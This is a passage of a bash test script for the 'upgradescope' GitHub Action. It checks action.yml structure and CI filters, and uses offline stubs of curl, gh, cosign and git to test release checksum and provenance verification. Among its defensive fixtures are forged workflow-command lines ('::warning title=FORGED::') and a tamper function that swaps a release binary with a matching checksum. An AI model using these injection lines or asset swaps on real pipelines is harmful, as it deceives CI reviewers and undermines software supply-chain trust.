#!/usr/bin/env bash
# Tests for the GitHub Action (make action-test; CI's action job). Offline:
# curl and go are stubs, releases are local files, and the scan cases run a
# binary built from this tree. Covers:
#   - both action.yml files: no ${{ }} expression inside a run: script, and
#     the same action apart from where run.sh lives; a description under
#     GitHub Marketplace's 125-character limit;
#   - ci.yml: a change to any file the action job tests triggers that job;
#   - action/run.sh install: input validation, sha256 verification against
#     the release's checksums.txt and the provenance check (gh attestation
#     verify, or cosign verify-blob; both fail closed, including on a
#     substituted archive whose checksums.txt matches; a gh without
#     `attestation` or without --source-ref, found by its --help, is no
#     verifier: cosign, else a clear failure), a commit SHA's release (the
#     newest tag there whose release is published; none published fails),
#     no source build ever with verify-provenance true (a failed download installs
#     nothing), the go install fallback only with verify-provenance false
#     and a Go toolchain, the pre-provenance releases (exactly v0.1.0 and
#     v0.1.1, never by version), a latest moved back to one of them from
#     any ref (a release tag, a branch, a commit SHA: fails), mutants of
#     both checks,
#     the version comparator, and version: preinstalled;
#   - action/run.sh scan: exit codes, outputs, annotations and the step
#     summary on action/testdata, the allow-incomplete, config, baseline
#     and write-baseline inputs, and an injection payload as data;
#   - every run: the log holds no workflow command but run.sh's own, as the
#     runner reads them (leading Unicode whitespace stripped).
set -euo pipefail
cd "$(dirname "$0")/.."

work=$(mktemp -d)
trap 'rm -rf "$work"' EXIT
: >"$work/results"
ok() { echo "ok   $1" | tee -a "$work/results"; }
fail() {
  echo "FAIL $1" >&2
  [ -z "${2:-}" ] || sed 's/^/     /' "$2" >&2
  echo "FAIL $1" >>"$work/results"
}

# --- the action.yml files -------------------------------------------------

# Lines of a run: script (the run: line and its block) holding ${{.
for yml in action.yml action/action.yml; do
  bad=$(awk '
    /^ *(- )?run:/ { match($0, /^ */); ind = RLENGTH; inrun = 1; if (index($0, "${{")) print FNR ": " $0; next }
    inrun { match($0, /^ */); if ($0 !~ /^ *$/ && RLENGTH <= ind) inrun = 0 }
    inrun && index($0, "${{") { print FNR ": " $0 }
  ' "$yml")
  if [ -z "$bad" ] && grep -q 'run:' "$yml"; then
    ok "$yml: no \${{ }} expression in a run: script"
  else
    echo "$bad" >"$work/out"
    fail "$yml: \${{ }} expression in a run: script (pass it through env:)" "$work/out"
  fi
done
# Every input reaches run.sh: both steps pass each one as INPUT_<NAME>
# (upper case, - as _), and run.sh reads no INPUT_ variable that is not
# an input.
inputs=$(awk '/^inputs:/ { on = 1; next } on && /^[^ #]/ { on = 0 } on && /^  [a-z-]+:$/ { gsub(/[ :]/, ""); print }' action.yml)
for i in $inputs; do
  var=INPUT_$(tr 'a-z-' 'A-Z_' <<<"$i")
  if [ "$(grep -cxF "        $var: \${{ inputs.$i }}" action.yml)" = 2 ]; then
    ok "action.yml passes input $i to both steps as $var"
  else
    grep -n "$var\|inputs\.$i" action.yml >"$work/out" || true
    fail "action.yml passes input $i to both steps as $var" "$work/out"
  fi
done
# run.sh's install reads the ref the action was used at (ACTION_REF), and
# the repository that ref belongs to (ACTION_REPOSITORY), to default
# version to the ref's release; the empty version default is what tells
# "unset" from an explicit latest.
for yml in action.yml action/action.yml; do
  if [ "$(grep -cxF '        ACTION_REF: ${{ github.action_ref }}' "$yml")" = 1 ] &&
    [ "$(grep -cxF '        ACTION_REPOSITORY: ${{ github.action_repository }}' "$yml")" = 1 ] &&
    awk '/^  version:$/ { on = 1; next } on && /^  [a-z-]+:$/ { on = 0 } on && /^    default: ""$/ { found = 1 } END { exit !found }' "$yml"; then
    ok "$yml passes github.action_ref and github.action_repository and leaves version unset by default"
  else
    grep -n 'ACTION_RE\|default:' "$yml" >"$work/out" || true
    fail "$yml passes github.action_ref and github.action_repository and leaves version unset by default" "$work/out"
  fi
done
for var in $(grep -o 'INPUT_[A-Z_]*' action/run.sh | sort -u); do
  if grep -qx "$var" < <(for i in $inputs; do echo "INPUT_$(tr 'a-z-' 'A-Z_' <<<"$i")"; done); then
    ok "run.sh's $var is an input"
  else
    echo "declare it under inputs: in both action.yml files" >"$work/out"
    fail "run.sh's $var is an input" "$work/out"
  fi
done
if diff <(sed 's#\$GITHUB_ACTION_PATH/action/run\.sh#$GITHUB_ACTION_PATH/run.sh#' action.yml) action/action.yml >"$work/out"; then
  ok "action.yml and action/action.yml are the same action"
else
  fail "action.yml and action/action.yml differ beyond the run.sh path" "$work/out"
fi
# GitHub Marketplace refuses a description of 125 characters or more
# ("Description must be less than 125 characters"). It reads action.yml at
# the release's tag, which never moves, so a long description costs a
# release (v0.2.1 could not be listed).
#
# yaml_description prints the top-level `description:` of the YAML file $1 as
# a YAML parser reads it, for the forms an action.yml can plausibly use
# (bash and awk only: this test runs on bare runners):
#   - a block scalar, > or |, with an optional chomping indicator (- or +)
#     and indentation digit in either order, then only an optional comment;
#     blank lines inside it are kept (a folded block turns n of them into n
#     newlines), more-indented lines are not folded, and the final newline
#     is kept, dropped or multiplied as the chomping indicator says;
#   - a plain scalar, on one line or continued over several (lines are
#     joined by one space, a blank line is a newline), up to a comment, a
#     blank-indented key or the end of the file;
#   - a quoted scalar (escapes are not decoded).
# CRLF line endings, and trailing whitespace after the indicator, do not
# change the result.
yaml_description() {
  awk '
    function trim(s) { sub(/^[ \t]+/, "", s); sub(/[ \t]+$/, "", s); return s }
    function indent(s,  t) { t = s; sub(/[^ ].*$/, "", t); return length(t) }
    function nl(n,  r) { r = ""; while (n-- > 0) r = r "\n"; return r }
    { sub(/\r$/, "") }
    mode == 0 && /^description:/ {
      v = $0; sub(/^description:[ \t]*/, "", v)
      if (v ~ /^#/) v = ""
      ind = v; sub(/[ \t]+#.*$/, "", ind); sub(/[ \t]+$/, "", ind)
      if (ind ~ /^[>|]([-+][1-9]?|[1-9][-+]?)?$/) {
        mode = 1; style = substr(ind, 1, 1); chomp = "clip"; blockind = 0
        if (ind ~ /-/) chomp = "strip"; else if (ind ~ /\+/) chomp = "keep"
        if (match(ind, /[1-9]/)) blockind = substr(ind, RSTART, 1) + 0
        next
      }
      sub(/[ \t]+#.*$/, "", v); text = trim(v); mode = 2; next
    }
    mode == 1 {
      if ($0 ~ /^[ \t]*$/) { blanks++; next }
      i = indent($0)
      if (blockind == 0) { if (i == 0) exit; blockind = i }
      if (i < blockind) exit
      s = substr($0, blockind + 1)
      more = (style == ">" && s ~ /^[ \t]/)
      if (!seen) { out = nl(blanks) s; seen = 1 }
      else if (style == "|") out = out nl(blanks + 1) s
      else if (blanks == 0 && !more && !prevmore) out = out " " s
      else out = out nl(blanks + (more || prevmore ? 1 : 0)) s
      prevmore = more; blanks = 0; next
    }
    mode == 2 {
      if ($0 ~ /^[ \t]*$/) { blanks++; next }
      if (indent($0) == 0) exit
      t = trim($0)
      if (t ~ /^#/) exit
      sub(/[ \t]+#.*$/, "", t)
      if (text == "" && !blanks) text = t
      else if (!blanks) text = text " " t
      else text = text nl(blanks) t
      blanks = 0
    }
    END {
      if (mode == 1) {
        if (!seen) val = (chomp == "keep") ? nl(blanks) : ""
        else if (chomp == "strip") val = out
        else if (chomp == "keep") val = out nl(blanks + 1)
        else val = out "\n"
      } else {
        val = text
        if (val ~ /^".*"$/ && length(val) > 1) val = substr(val, 2, length(val) - 2)
        else if (val ~ /^'"'"'.*'"'"'$/ && length(val) > 1) { val = substr(val, 2, length(val) - 2); gsub(/'"'"''"'"'/, "'"'"'", val) }
      }
      printf "%s", val
    }' "$1"
}
# desc_verdict FILE prints "N pass|fail": the description's length in
# characters, and whether Marketplace takes it (not empty, under 125, not an
# indicator that was not understood).
desc_verdict() {
  yaml_description "$1" >"$work/desc"
  local n
  n=$(wc -m <"$work/desc" | tr -d ' ')
  if [ "$n" -gt 0 ] && [ "$n" -lt 125 ] && ! grep -q '^[>|]' "$work/desc"; then
    echo "$n pass"
  else
    echo "$n fail"
  fi
}
# The forms, each with the length a YAML parser (PyYAML) gives it, counted
# by hand: they are not computed by yaml_description. A 124-character
# description passes and a 125-character one fails in every form; the
# 247-character description v0.2.1 shipped fails in every form.
rep() { printf '%*s' "$1" '' | tr ' ' "$2"; }
a124=$(rep 124 a) a125=$(rep 125 a) sp=$(rep 3 " ")
old1="Gate rendered Kubernetes manifests on upgrade readiness: removed and"
old2="deprecated APIs for a target version, as SARIF, outputs and a step summary."
old3="Exit code 2 (findings at/above fail-on, or an unknown verdict unless"
old4="allow-incomplete) fails the step."
mkdir -p "$work/desc-cases"
desc_n=0 desc_bad=0
# dcase NAME LENGTH pass|fail [crlf] < file content
dcase() {
  local f="$work/desc-cases/$((++desc_n)).yml" got
  if [ "${4:-}" = crlf ]; then sed 's/$/\r/' >"$f"; else cat >"$f"; fi
  got=$(desc_verdict "$f")
  if [ "$got" != "$2 $3" ]; then
    desc_bad=$((desc_bad + 1))
    printf 'case "%s": want "%s %s", got "%s"\n' "$1" "$2" "$3" "$got" >>"$work/desc-out"
  fi
}
: >"$work/desc-out"
dcase "folded, two lines" 9 pass <<EOF
name: x
description: >-
  aaaa
  bbbb
author: y
EOF
dcase "124 characters in a block" 124 pass <<EOF
description: >-
  $a124
author: y
EOF
dcase "125 characters in a block" 125 fail <<EOF
description: >-
  $a125
author: y
EOF
dcase "124 characters, trailing spaces after the indicator" 124 pass <<EOF
description: >-$sp
  $a124
author: y
EOF
dcase "125 characters, trailing spaces after the indicator" 125 fail <<EOF
description: >-$sp
  $a125
author: y
EOF
dcase "124 characters, CRLF" 124 pass crlf <<EOF
description: >-
  $a124
author: y
EOF
dcase "125 characters, CRLF" 125 fail crlf <<EOF
description: >-
  $a125
author: y
EOF
dcase "125 characters folded over three lines (50, 50, 23)" 125 fail <<EOF
description: >-
  $(rep 50 a)
  $(rep 50 b)
  $(rep 23 c)
author: y
EOF
dcase "124 characters folded over three lines (50, 50, 22)" 124 pass <<EOF
description: >-
  $(rep 50 a)
  $(rep 50 b)
  $(rep 22 c)
author: y
EOF
dcase "a blank line inside a folded block is a newline" 5 pass <<EOF
description: >-
  aa

  bb
author: y
EOF
dcase "two blank lines inside a folded block are two newlines" 6 pass <<EOF
description: >-
  aa


  bb
author: y
EOF
dcase "a comment after the indicator" 3 pass <<EOF
description: >- # shown on Marketplace
  abc
author: y
EOF
dcase "an indentation indicator, a more-indented line keeps its break" 9 pass <<EOF
description: >2-
  abc
    def
author: y
EOF
dcase "an indentation indicator before the chomping one" 8 pass <<EOF
description: >-2
  abc
  defg
author: y
EOF
dcase "a plain scalar continued over three lines" 11 pass <<EOF
description: aaa
  bbb
  ccc
author: y
EOF
dcase "a plain scalar that starts on the next line" 7 pass <<EOF
description:
  aaa
  bbb
author: y
EOF
dcase "a plain scalar, 124 characters" 124 pass <<EOF
description: $a124
author: y
EOF
dcase "a plain scalar, 125 characters" 125 fail <<EOF
description: $a125
author: y
EOF
dcase "a plain scalar with a comment" 3 pass <<EOF
description: abc # not part of it
author: y
EOF
dcase "a double-quoted scalar" 3 pass <<EOF
description: "abc"
author: y
EOF
dcase "a literal block keeps its line breaks" 3 pass <<EOF
description: |-
  a
  b
author: y
EOF
dcase "a folded block, clipped, keeps the final newline" 4 pass <<EOF
description: >
  abc
author: y
EOF
dcase "a folded block, kept, keeps the trailing blank line too" 5 pass <<EOF
description: >+
  abc

author: y
EOF
dcase "a block at the end of the file" 3 pass <<EOF
description: >-
  abc
EOF
dcase "a nested description is not the action's" 3 pass <<EOF
inputs:
  path:
    description: this one is long enough to not count at all
description: abc
EOF
dcase "the 247-character description of v0.2.1, folded" 247 fail <<EOF
description: >-
  $old1
  $old2
  $old3
  $old4
author: y
EOF
dcase "the 247-character description, trailing spaces after the indicator" 247 fail <<EOF
description: >-$sp
  $old1
  $old2
  $old3
  $old4
author: y
EOF
dcase "the 247-character description, CRLF" 247 fail crlf <<EOF
description: >-
  $old1
  $old2
  $old3
  $old4
author: y
EOF
dcase "the 247-character description, with a comment" 247 fail <<EOF
description: >- # too long
  $old1
  $old2
  $old3
  $old4
author: y
EOF
dcase "the 247-character description, with an indentation indicator" 247 fail <<EOF
description: >2-
  $old1
  $old2
  $old3
  $old4
author: y
EOF
dcase "the 247-character description, blank line between its lines" 247 fail <<EOF
description: >-
  $old1

  $old2
  $old3
  $old4
author: y
EOF
dcase "the 247-character description, literal" 247 fail <<EOF
description: |-
  $old1
  $old2
  $old3
  $old4
author: y
EOF
dcase "the 247-character description, plain over four lines (the colon made a comma, as YAML needs)" 247 fail <<EOF
description: ${old1/: /, }
  $old2
  $old3
  $old4
author: y
EOF
dcase "an empty block" 0 fail <<EOF
description: >-
author: y
EOF
dcase "no description" 0 fail <<EOF
name: x
author: y
EOF
dcase "an indicator that is not one" 3 fail <<EOF
description: >-x
author: y
EOF
if [ "$desc_bad" = 0 ]; then
  ok "the description reader counts $desc_n forms as a YAML parser does (124 passes, 125 and v0.2.1's 247 fail)"
else
  fail "the description reader counts $desc_n forms as a YAML parser does" "$work/desc-out"
fi
for yml in action.yml action/action.yml; do
  v=$(desc_verdict "$yml")
  if [ "${v#* }" = pass ]; then
    ok "$yml: the description is ${v% *} characters, under Marketplace's 125"
  else
    printf '%s characters: %s\n' "${v% *}" "$(cat "$work/desc")" >"$work/out"
    fail "$yml: the description must be under 125 characters for GitHub Marketplace" "$work/out"
  fi
done
# On PRs and pushes, CI's action job runs only when the changes job's
# action filter matches; each file the job tests must be in it. The release
# filter gates release-check (GoReleaser snapshot and multi-arch images, up
# to 30 minutes), which tests none of the scan or report code, so the
# action's files stay out of it.
ci=.github/workflows/ci.yml
filter() { awk -v name="$1" '$0 ~ "^ *" name ":$" { on = 1; next } on && !/^ *(- |#)/ { on = 0 } on' "$ci"; }
job() { awk -v name="$1" '$0 == "  " name ":" { on = 1; next } on && /^  [^ ]/ { on = 0 } on' "$ci"; }
action_filter=$(filter action) release_filter=$(filter release)
# The binary's own inputs come from the package graph, not a hand copy: a
# change in any package it links (or the data embedded in one) changes what
# the action job checks.
mod=$(go list -m)
built_from=$(go list -deps -f '{{if not .Standard}}{{.ImportPath}}{{end}}' ./cmd/upgradescope |
  sed -n "s|^$mod/||p" | cut -d/ -f1 | sort -u | sed 's|$|/**|')
set -f # the patterns are literal filter entries, not globs to expand
for f in action.yml 'action/**' hack/action_test.sh "$ci" Makefile go.mod go.sum $built_from; do
  if grep -qxF "              - '$f'" <<<"$action_filter"; then
    ok "ci.yml's action filter runs the action job on $f"
  else
    echo "add '$f' to the changes job's action filter in $ci" >"$work/out"
    fail "ci.yml's action filter runs the action job on $f" "$work/out"
  fi
done
set +f
if grep -qE '^      action: \$\{\{ steps\.[a-z]+\.outputs\.action \}\}$' <<<"$(job changes)" &&
  grep -qF "needs.changes.outputs.action == 'true'" <<<"$(job action)"; then
  ok "the action job runs on the changes job's action output"
else
  job action >"$work/out"
  fail "the action job runs on the changes job's action output" "$work/out"
fi
if [ -n "$release_filter" ] && ! grep -E "internal/|'action\.yml'|'action/\*\*'|action_test" <<<"$release_filter" >"$work/out"; then
  ok "ci.yml's release filter leaves the action's files to the action filter"
else
  fail "ci.yml's release filter leaves the action's files to the action filter" "$work/out"
fi

# --- stubs ----------------------------------------------------------------

# A sandbox PATH with the tools run.sh uses and no go; stub dirs are put in
# front of it per case.
mkdir -p "$work/sys"
for t in bash sh env cat chmod cp mkdir mktemp rm rmdir tar gzip awk sed grep head tr uname jq sha256sum shasum perl; do
  p=$(command -v "$t" || true)
  [ -z "$p" ] || ln -s "$p" "$work/sys/$t"
done

releases=https://github.com/abd-ulbasit/upgradescope/releases
os=$(uname -s | tr '[:upper:]' '[:lower:]')
case "$(uname -m)" in x86_64 | amd64) arch=amd64 ;; *) arch=arm64 ;; esac
asset="upgradescope_${os}_${arch}.tar.gz"

# curl: serves $releases/download/<tag>/<file> from $work/rel/<tag>/<file>
# and redirects $releases/latest to $STUB_LATEST; logs every URL. The
# releases/tags/<tag> API answers 200 when $work/rel/<tag> exists, else 404
# (a tag whose release is not published), or $STUB_API_FAIL's status for
# every tag; it logs the request headers. With STUB_CURL_RETRIES=1 every
# download fails as a retried transient error.
mkdir -p "$work/stub-curl"
cat >"$work/stub-curl/curl" <<EOF
#!/usr/bin/env bash
out= fmt= url= hdr=
echo "\$*" >>"$work/argv"
while [ \$# -gt 0 ]; do
  case \$1 in -o) out=\$2; shift ;; -w) fmt=\$2; shift ;; -H) hdr="\$hdr[\$2]"; shift ;; -K) hdr="\$hdr[\$(sed -n 's/^header = "\(.*\)"\$/\1/p')]"; shift ;; -*) ;; *) url=\$1 ;; esac
  shift
done
echo "curl \$url" >>"$work/calls"
case \$url in
  "$releases/latest")
    [ -n "\${STUB_LATEST:-}" ] || { echo "curl: (22) The requested URL returned error: 404" >&2; exit 22; }
    [ "\$fmt" != '%{url_effective}' ] || printf '%s' "$releases/tag/\$STUB_LATEST" ;;
  "https://api.github.com/repos/abd-ulbasit/upgradescope/releases/tags/"*)
    echo "curl-headers \$hdr" >>"$work/calls"
    code=200
    # STUB_API_REJECT_AUTH: an enterprise token is rejected by github.com (401), an anonymous request is not.
    if [ -n "\${STUB_API_REJECT_AUTH:-}" ] && [[ \$hdr == *Authorization* ]]; then code=401; elif [ -n "\${STUB_API_FAIL:-}" ]; then code=\$STUB_API_FAIL; elif [ ! -d "$work/rel/\${url##*/}" ]; then code=404; fi
    [ "\$fmt" != '%{http_code}' ] || printf '%s' "\$code"
    # Like curl -f: only 400 and above fail; a 2xx or 3xx answer exits 0.
    [ "\$code" -lt 400 ] || { echo "curl: (22) The requested URL returned error: \$code" >&2; exit 22; } ;;
  "$releases/download/"*)
    f="$work/rel/\${url#"$releases/download/"}"
    # The rate-limit fallback asks for checksums.txt of a tag with -w
    # %{http_code}, no -f, following the redirect: the status is the
    # answer. STUB_PROBE_FAIL sets it for every tag.
    if [ "\$fmt" = '%{http_code}' ]; then
      code=200
      if [ -n "\${STUB_PROBE_FAIL:-}" ]; then code=\$STUB_PROBE_FAIL; elif [ ! -f "\$f" ]; then code=404; fi
      printf '%s' "\$code"
      exit 0
    fi
    if [ -n "\${STUB_CURL_RETRIES:-}" ]; then
      # A transient failure under --retry: a line per retry, then the
      # attempts' errors, the last one being curl's final error.
      for i in 1 2 3 4 5 6; do echo "Warning: Problem : HTTP error. Will retry in 1 seconds. \$i retries left." >&2; done
      echo "curl: (22) The requested URL returned error: 503" >&2
      echo "curl: (22) The requested URL returned error: 503" >&2
      exit 22
    fi
    [ -f "\$f" ] || { echo "curl: (22) The requested URL returned error: 404" >&2; exit 22; }
    cp "\$f" "\$out" ;;
  *) exit 6 ;;
esac
EOF
# go: "builds" a stub upgradescope into $work/gobin.
mkdir -p "$work/stub-go"
cat >"$work/stub-go/go" <<EOF
#!/usr/bin/env bash
echo "go \$*" >>"$work/calls"
case "\$1 \${2:-}" in
  "env GOBIN") echo "$work/gobin" ;;
  install*) mkdir -p "$work/gobin" && printf '#!/bin/sh\necho built from source\n' >"$work/gobin/upgradescope" && chmod +x "$work/gobin/upgradescope" ;;
esac
EOF
# git: answers only `git ls-remote --tags <this repository>`, with
# $work/ls-remote, or fails as an unreachable host with STUB_GIT_FAIL=1.
mkdir -p "$work/stub-git"
cat >"$work/stub-git/git" <<EOF
#!/usr/bin/env bash
echo "git \$*" >>"$work/calls"
echo "git-env cwd=\$PWD ceiling=\${GIT_CEILING_DIRECTORIES-} gitdir=\${GIT_DIR-unset} worktree=\${GIT_WORK_TREE-unset}" >>"$work/calls"
[ "\$*" = "-c http.lowSpeedLimit=1000 -c http.lowSpeedTime=30 ls-remote --tags https://github.com/abd-ulbasit/upgradescope" ] || exit 129
if [ -n "\${STUB_GIT_FAIL:-}" ]; then
  echo "fatal: unable to access 'https://github.com/abd-ulbasit/upgradescope/': Could not resolve host: github.com" >&2
  exit 128
fi
cat "$work/ls-remote"
EOF
chmod +x "$work/stub-curl/curl" "$work/stub-go/go" "$work/stub-git/git"
# gh: with STUB_GH_OLD=1, a gh from before `gh attestation` (before 2.49),
# as on some self-hosted runners: every such call fails as an unknown
# command. With STUB_GH_NOSOURCEREF=1, a gh from 2.49 to 2.67: it has
# `attestation verify`, but its --help does not list --source-ref and a call
# with it fails as cobra does, "unknown flag". Otherwise (gh 2.68 and later)
# `gh attestation verify --help` lists the flags, and it answers
# `gh attestation verify <file> --repo <this repository>
# --signer-workflow <its release.yml> --source-ref refs/tags/<tag>
# --deny-self-hosted-runners`: verified when the file's sha256 is in
# $work/attest/<tag> (what release.yml's attestation covers for that tag),
# else it fails as gh does, with a line that would forge an annotation if
# run.sh relayed it unprefixed.
mkdir -p "$work/stub-gh" "$work/attest"
cat >"$work/stub-gh/gh" <<EOF
#!/usr/bin/env bash
echo "gh \$*" >>"$work/calls"
if [ -n "\${STUB_GH_OLD:-}" ]; then
  echo "unknown command \"\$1\" for \"gh\""
  echo "::warning title=FORGED::from an old gh"
  exit 1
fi
[ "\$1 \$2" = "attestation verify" ] || exit 2
if [ "\${3:-}" = --help ]; then
  echo "Verify the integrity and provenance of an artifact using its associated cryptographically signed attestations."
  echo
  echo "Flags:"
  echo "      --cert-oidc-issuer string   Issuer of the OIDC token (default \"https://token.actions.githubusercontent.com\")"
  if [ -n "\${STUB_GH_BOOLVALUES:-}" ]; then
    echo "      --deny-self-hosted-runners[=true|false]   Fail verification for attestations generated on self-hosted runners"
  else
    echo "      --deny-self-hosted-runners  Fail verification for attestations generated on self-hosted runners"
  fi
  echo "  -o, --owner string              GitHub organization to scope attestation lookup by"
  echo "  -R, --repo string               Repository name in the format <owner>/<repo>"
  echo "      --signer-repo string        Repository of reusable workflow that signed attestation"
  echo "      --signer-workflow string    Workflow that signed attestation"
  if [ -z "\${STUB_GH_NOSOURCEREF:-}" ]; then
    echo "      --signer-digest string      Digest associated with the signer workflow"
    echo "      --source-ref string         Ref associated with the source workflow"
  fi
  exit 0
fi
if [ -n "\${STUB_GH_NOSOURCEREF:-}" ]; then
  for a; do [ "\$a" != --source-ref ] || { echo "unknown flag: --source-ref"; echo "Usage:  gh attestation verify [<file-path> | oci://<image-uri>] [--owner | --repo] [flags]"; exit 1; }; done
fi
file=\$3
[ "\$4 \$5 \$6 \$7" = "--repo abd-ulbasit/upgradescope --signer-workflow abd-ulbasit/upgradescope/.github/workflows/release.yml" ] &&
  [ "\$8" = --source-ref ] && [ "\${10}" = --deny-self-hosted-runners ] && [ \$# = 10 ] || { echo "stub gh: unexpected flags: \$*" >&2; exit 2; }
tag=\${9#refs/tags/}
sum=\$(sha256sum "\$file" 2>/dev/null || shasum -a 256 "\$file")
if grep -qx "\${sum%% *}" "$work/attest/\$tag" 2>/dev/null; then
  echo "Loaded 1 attestation from GitHub API"
  echo "Verification succeeded!"
  exit 0
fi
echo "Loaded 0 attestations from GitHub API"
echo "::warning title=FORGED::from gh"
echo "Verification failed: no matching attestations found"
exit 1
EOF
# cosign: answers only `cosign verify-blob <checksums.txt> --bundle <b>
# --certificate-identity <id> --certificate-oidc-issuer <GitHub's>`: the
# bundle holds the identity and the sha256 of the checksums.txt it signed.
mkdir -p "$work/stub-cosign"
cat >"$work/stub-cosign/cosign" <<EOF
#!/usr/bin/env bash
echo "cosign \$*" >>"$work/calls"
[ "\$1 \$3 \$5 \$7" = "verify-blob --bundle --certificate-identity --certificate-oidc-issuer" ] &&
  [ "\$8" = https://token.actions.githubusercontent.com ] && [ \$# = 8 ] || { echo "stub cosign: unexpected: \$*" >&2; exit 2; }
sum=\$(sha256sum "\$2" 2>/dev/null || shasum -a 256 "\$2")
if [ "\$(cat "\$4")" = "identity=\$6 sha=\${sum%% *}" ]; then echo "Verified OK"; exit 0; fi
echo "Error: none of the expected identities matched what was in the certificate"
echo "::error title=FORGED::from cosign"
exit 1
EOF
chmod +x "$work/stub-gh/gh" "$work/stub-cosign/cosign"
# The tags at each commit, as git ls-remote --tags lists them: an annotated
# tag's own object on refs/tags/<tag>, the commit it points at on
# refs/tags/<tag>^{}; a lightweight tag only the commit.
sha_rc=cccccccccccccccccccccccccccccccccccccccc    # v0.2.0-rc.2, annotated
sha_rc_tag=1111111111111111111111111111111111111111 # v0.2.0-rc.2's tag object
sha_light=dddddddddddddddddddddddddddddddddddddddd # v9.9.4, lightweight
sha_two=ffffffffffffffffffffffffffffffffffffffff   # v9.9.9-rc.1 and v9.9.9 (published), v9.9.10 (tagged, no release)
sha_unpub=9999999999999999999999999999999999999999 # v9.9.11 and v9.9.12-rc.1, neither with a release
sha_float=bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb # only v0 and nightly, no release
sha_none=0123456789abcdef0123456789abcdef01234567  # no tag at all
tab=$'\t'
cat >"$work/ls-remote" <<EOF
2222222222222222222222222222222222222222${tab}refs/tags/v0
$sha_float${tab}refs/tags/v0^{}
$sha_float${tab}refs/tags/nightly
$sha_rc_tag${tab}refs/tags/v0.2.0-rc.2
$sha_rc${tab}refs/tags/v0.2.0-rc.2^{}
$sha_light${tab}refs/tags/v9.9.4
3333333333333333333333333333333333333333${tab}refs/tags/v9.9.9
$sha_two${tab}refs/tags/v9.9.9^{}
4444444444444444444444444444444444444444${tab}refs/tags/v9.9.9-rc.1
$sha_two${tab}refs/tags/v9.9.9-rc.1^{}
5555555555555555555555555555555555555555${tab}refs/tags/v9.9.10
$sha_two${tab}refs/tags/v9.9.10^{}
6666666666666666666666666666666666666666${tab}refs/tags/v9.9.11
$sha_unpub${tab}refs/tags/v9.9.11^{}
7777777777777777777777777777777777777777${tab}refs/tags/v9.9.12-rc.1
$sha_unpub${tab}refs/tags/v9.9.12-rc.1^{}
EOF

# release <tag> <checksums-mode: ok|bad|missing|none> [no-archive]: a
# release as release.yml publishes it: the archive, checksums.txt, the
# archive's attestation (in $work/attest/<tag>) and checksums.txt's cosign
# bundle.
release() {
  local d="$work/rel/$1"
  mkdir -p "$d" "$work/pkg"
  # --version prints a block since v0.2.0; the log keeps its first line.
  printf '#!/bin/sh\nprintf "upgradescope %s\\n  commit:        0000000\\n"\n' "$1" >"$work/pkg/upgradescope"
  chmod +x "$work/pkg/upgradescope"
  [ "${3:-}" = no-archive ] || tar -czf "$d/$asset" -C "$work/pkg" upgradescope
  case $2 in
    ok) (cd "$d" && { sha256sum "$asset" 2>/dev/null || shasum -a 256 "$asset"; }) >"$d/checksums.txt" ;;
    bad) echo "0000000000000000000000000000000000000000000000000000000000000000  $asset" >"$d/checksums.txt" ;;
    missing) echo "0000000000000000000000000000000000000000000000000000000000000000  upgradescope_plan9_amd64.tar.gz" >"$d/checksums.txt" ;;
    none) ;;
  esac
  [ ! -f "$d/$asset" ] || sum "$d/$asset" >>"$work/attest/$1"
  [ ! -f "$d/checksums.txt" ] ||
    echo "identity=https://github.com/abd-ulbasit/upgradescope/.github/workflows/release.yml@refs/tags/$1 sha=$(sum "$d/checksums.txt")" \
      >"$d/checksums.txt.sigstore.json"
}
sum() { { sha256sum "$1" 2>/dev/null || shasum -a 256 "$1"; } | awk '{ print $1 }'; }
# tamper <tag>: what anything that can replace a release's assets can do: a
# different binary, and a checksums.txt that matches it. The attestation
# and the cosign bundle stay the original's.
tamper() {
  local d="$work/rel/$1"
  printf '#!/bin/sh\necho "upgradescope %s (substituted)"\n' "$1" >"$work/pkg/upgradescope"
  tar -czf "$d/$asset" -C "$work/pkg" upgradescope
  (cd "$d" && { sha256sum "$asset" 2>/dev/null || shasum -a 256 "$asset"; }) >"$d/checksums.txt"
}
release v9.9.9 ok
release v9.9.8 bad
release v9.9.7 missing
release v9.9.6 none no-archive
release v9.9.5 none
release v9.9.4 ok
release v9.9.9-rc.1 ok
release v0.2.0-rc.2 ok
release v0.2.0 ok
release v0.2.0-rc.10 ok
release v0.2.0-beta ok
release v0.2.0-rc.2a ok
release v0.1.1-hotfix ok
# Published without provenance: v0.1.0 and v0.1.1 as they are; v0.2.0-rc.1
# (a tag that was never published as a release) and v0.1.2 (numerically
# among v0.1.x) as a release not on the list would be.
for t in v0.1.0 v0.1.1 v0.2.0-rc.1 v0.1.2; do
  release "$t" ok && rm "$work/attest/$t" "$work/rel/$t/checksums.txt.sigstore.json"
done
release v9.9.3 ok && tamper v9.9.3
release v9.9.1 ok
mv "$work/attest/v9.9.1" "$work/attest/v9.9.0" # v9.9.1's archive, attested for another tag
release v9.8.0 ok && rm "$work/rel/v9.8.0/checksums.txt.sigstore.json"

# The real binary, for the scan cases.
mkdir -p "$work/real"
go build -o "$work/real/upgradescope" ./cmd/upgradescope

# run <cmd> <path-prefix> [env...]: action/run.sh <cmd> as a step of a fresh
# job; output in $work/out, the step's runner files in $rt, RUNNER_TEMP in
# $tmp. With same_job=1, a later step of the last run's job: its own runner
# files, the same RUNNER_TEMP. With script=<file>, that file runs instead of
# action/run.sh (the mutants).
run() {
  local cmd=$1 prefix=$2
  shift 2
  rt="$work/rt$((++n))"
  [ -n "${same_job:-}" ] || tmp="$rt/tmp"
  mkdir -p "$rt" "$tmp"
  : >"$rt/output" && : >"$rt/path" && : >"$rt/summary" && : >"$work/calls" && : >"$work/argv"
  code=0
  # gh, to verify attestations, is on PATH as on GitHub-hosted runners,
  # unless the case sets verifier (the stub dirs to use instead, or none).
  env -i HOME="$HOME" PATH="$prefix${verifier-$work/stub-gh:}$work/sys" RUNNER_TEMP="$tmp" \
    GITHUB_OUTPUT="$rt/output" GITHUB_PATH="$rt/path" GITHUB_STEP_SUMMARY="$rt/summary" \
    INPUT_PATH=action/testdata/removed INPUT_TARGET=1.36 INPUT_FAIL_ON=blocker INPUT_VERSION=v9.9.9 \
    "$@" bash "${script:-action/run.sh}" "$cmd" >"$work/out" 2>&1 || code=$?
  forged "$work/out" | sed "s/^/run $n ($cmd): /" >>"$work/forged"
}
n=0
: >"$work/forged"
# forged <file>: each line of the log that the runner would read as a
# workflow command but that is not one run.sh writes. The runner splits the
# log at line breaks, strips all leading Unicode whitespace (.NET's
